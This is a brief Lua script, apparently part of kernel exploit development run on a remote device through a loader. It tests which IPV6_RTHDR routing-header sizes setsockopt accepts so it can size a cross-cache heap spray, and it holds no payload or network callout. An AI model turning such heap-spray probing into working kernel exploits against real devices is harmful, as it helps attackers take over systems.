-- Find the max working IPV6_RTHDR type-0 size (and errno) for the cross-cache page-granular spray.
-- Run: python3 send_lua.py 192.168.48.93 9026 rthdr_size.lua
syscall.resolve({ getpid = 20, socket = 97, close = 6, setsockopt = 105 })
local AF_INET6, SOCK_DGRAM, IPPROTO_IPV6, IPV6_RTHDR = 28, 2, 41, 51
local function num(x) if type(x)=="number" then return x end return x:tonumber() end
local function errstr() if get_error_string then return tostring(get_error_string()) end return "?" end
function main()
  print("[RSZ] pid=" .. num(syscall.getpid()))
  for _, nseg in ipairs({ 9, 29, 60, 100, 126, 127 }) do
    local rtlen = 8 + nseg * 16
    local p = memory.alloc(rtlen); for i = 0, rtlen - 1 do memory.write_byte(p + i, 0) end
    memory.write_byte(p + 1, 2 * nseg)  -- ip6r0_len
    memory.write_byte(p + 2, 0)         -- type 0
    memory.write_byte(p + 3, 0)         -- segleft 0
    local s = num(syscall.socket(AF_INET6, SOCK_DGRAM, 0))
    local r = num(syscall.setsockopt(s, IPPROTO_IPV6, IPV6_RTHDR, p, rtlen))
    print(string.format("[RSZ] nseg=%3d len=%4d setsockopt=%d err=%s", nseg, rtlen, r, errstr()))
    syscall.close(s)
  end
  -- also try segleft=nseg
  for _, nseg in ipairs({ 29, 127 }) do
    local rtlen = 8 + nseg * 16
    local p = memory.alloc(rtlen); for i = 0, rtlen - 1 do memory.write_byte(p + i, 0) end
    memory.write_byte(p + 1, 2 * nseg); memory.write_byte(p + 2, 0); memory.write_byte(p + 3, nseg)
    local s = num(syscall.socket(AF_INET6, SOCK_DGRAM, 0))
    local r = num(syscall.setsockopt(s, IPPROTO_IPV6, IPV6_RTHDR, p, rtlen))
    print(string.format("[RSZ] nseg=%3d segleft=%d setsockopt=%d err=%s", nseg, nseg, r, errstr()))
    syscall.close(s)
  end
  print("[RSZ] done")
end
main()
